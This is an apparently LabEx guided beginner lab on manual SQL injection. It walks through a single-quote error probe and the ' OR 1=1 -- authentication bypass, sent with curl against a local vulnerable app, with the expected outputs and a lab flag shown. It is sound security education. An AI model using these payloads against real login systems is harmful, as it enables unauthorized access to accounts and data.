# Manual SQL Injection (SQLi) Basics

| | |
|---|---|
| Type | Guided Lab |
| Level | Beginner |
| Time | 20 min |
| Access | Free |
| Content here | Full |
| In courses | none (skill tree only) |
| Skills | Web Application Risks, Authentication, Input Validation, Output Redirection, File Viewing |
| Lab page | [https://labex.io/labs/linux-manual-sql-injection-sqli-basics-656156](https://labex.io/labs/linux-manual-sql-injection-sqli-basics-656156) |

> In this lab, you will learn the absolute fundamentals of SQL Injection (SQLi). By understanding how backend databases process queries, you will manually manipulate web login forms using boolean logic payloads (e.g., ' OR 1=1 --) to completely bypass authentication mechanisms.

## Steps

1. Introduction
2. Understand SQL Syntax Context *(checked)*
3. Identify SQLi Vulnerability (Errors) *(checked)*
4. Craft Authentication Bypass Payload *(checked)*
5. Access the Admin Dashboard *(checked)*
6. Summary

---

## 1. Introduction

In this lab, you will learn the absolute fundamentals of SQL Injection (SQLi). SQL Injection is a critical web security vulnerability that allows an attacker to interfere with the queries that an application makes to its database.

The core issue is the same pattern you saw in command injection: application code is mixing user-controlled data with an instruction language, this time SQL instead of a shell.

By understanding how backend databases process queries, you will manually manipulate web login forms using boolean logic payloads to completely bypass authentication mechanisms. You will interact with a locally hosted, vulnerable web application using command-line tools to observe how improper input handling leads to unauthorized access.

## 2. Understand SQL Syntax Context

In this step, you will learn how a standard backend database query works during a login process. A local web application is currently running in your environment on port `5000`.

When a user attempts to log in, the web application takes the provided username and password and inserts them into a database query. A typical SQL query for authentication looks like this:

Seeing the query structure first is important because SQL injection is fundamentally a syntax problem. The payload works only because it changes how the database parser interprets the statement.

```sql
SELECT * FROM users WHERE username = 'provided_username' AND password = 'provided_password'
```

If the database finds a matching row where both the username and password are correct, the user is logged in. If not, the login fails.

Let's simulate a normal, failed login attempt using the `curl` command. We will send a POST request to the `/login` endpoint with a dummy username and password.

Run the following command in your terminal:

```bash
curl -s -X POST -d "username=guest&password=guest" http://localhost:5000/login
```

You should see an output indicating that the login failed, similar to this:

```plaintext
<h1>Login Failed</h1><p>Invalid credentials.</p>
```

This happens because the backend query became `SELECT * FROM users WHERE username = 'guest' AND password = 'guest'`, and no such user exists in the database.

*This step is checked by the lab.*

## 3. Identify SQLi Vulnerability (Errors)

In this step, you will test the web application to see if it is vulnerable to SQL Injection.

The most common way to test for SQLi is to input a single quote character (`'`). If the application takes your input and directly pastes it into the SQL query without sanitizing it, the single quote will prematurely close the string in the SQL statement.

This is why simple syntax probes are so valuable. A single character can reveal whether your input is being treated safely or as part of the query grammar.

For example, if you input `admin'`, the backend query becomes:

```sql
SELECT * FROM users WHERE username = 'admin'' AND password = '...'
```

The extra single quote breaks the SQL syntax, which often causes the database to throw an error. If the web application displays this error, it is a strong indicator that the application is vulnerable.

Let's test this by sending a single quote in the username field. Run the following command:

```bash
curl -s -X POST -d "username=admin'&password=guest" http://localhost:5000/login
```

You should observe a different response this time:

```plaintext
<h1>Database Error</h1><p>Syntax error in query.</p>
```

This error confirms that our input is directly interacting with the database structure, meaning the application is vulnerable to SQL Injection.

*This step is checked by the lab.*

## 4. Craft Authentication Bypass Payload

In this step, you will construct a malicious payload to bypass the login mechanism entirely.

Since we know the application is vulnerable, we can inject SQL commands that alter the logic of the query. A classic authentication bypass payload is `' OR 1=1 --`. Let's break down how this works. The single quote (`'`) closes the username string field. The `OR 1=1` statement adds a condition that is always true. Finally, the `--` characters signify the start of a comment in SQL, telling the database to ignore the rest of the query (such as the password check).

Boolean-based bypasses are a good first SQLi technique because they show the logic flaw very clearly: you are not guessing the password, you are rewriting the condition that decides access.

When we inject this into the username field, the backend query transforms into:

```sql
SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = '...'
```

Because `1=1` is always true, and the password check is commented out, the database returns the first user it finds (usually the administrator), granting us access without needing a password.

Because our payload contains spaces and special characters, we need to ensure it is properly formatted for an HTTP request. We will use `curl` with the `--data-urlencode` flag, which safely encodes these characters before sending them to the server.

Run the following command to test the payload:

```bash
curl -s -X POST --data-urlencode "username=' OR 1=1 --" --data-urlencode "password=" http://localhost:5000/login
```

You should see a successful login response:

```plaintext
<h1>Welcome Admin!</h1><p>Flag: LABEX{SQLi_Bypass_Success}</p>
```

*This step is checked by the lab.*

## 5. Access the Admin Dashboard

In this step, you will execute the successful payload and save the output to a file, simulating the process of accessing and saving restricted dashboard content.

In a real-world scenario, bypassing authentication would grant you access to a sensitive dashboard, user data, or administrative controls. To document our successful bypass, we will redirect the output of our `curl` command into an HTML file within our project directory.

Run the following command to execute the injection and save the result:

```bash
curl -s -X POST --data-urlencode "username=' OR 1=1 --" --data-urlencode "password=" http://localhost:5000/login > ~/project/dashboard.html
```

This command will not display any output on the screen because the `>` operator redirects the output directly into the `dashboard.html` file.

Now, let's read the contents of the file to verify that we have successfully captured the admin dashboard and the secret flag. Run the following command:

```bash
cat ~/project/dashboard.html
```

You should see the captured HTML content:

```plaintext
<h1>Welcome Admin!</h1><p>Flag: LABEX{SQLi_Bypass_Success}</p>
```

Congratulations! You have successfully identified a SQL injection vulnerability, crafted a boolean logic payload, bypassed the authentication mechanism, and accessed restricted administrative content.

*This step is checked by the lab.*

## 6. Summary

In this lab, you learned the fundamental concepts of SQL Injection (SQLi) and how it can be exploited to bypass authentication. You started by understanding how backend databases process standard login queries. You then identified a vulnerability by injecting a single quote to trigger a database syntax error. Finally, you crafted a boolean logic payload (`' OR 1=1 --`) to manipulate the SQL query structure, successfully bypassing the password check and gaining unauthorized administrative access. This hands-on experience highlights the critical importance of sanitizing user input in web applications.

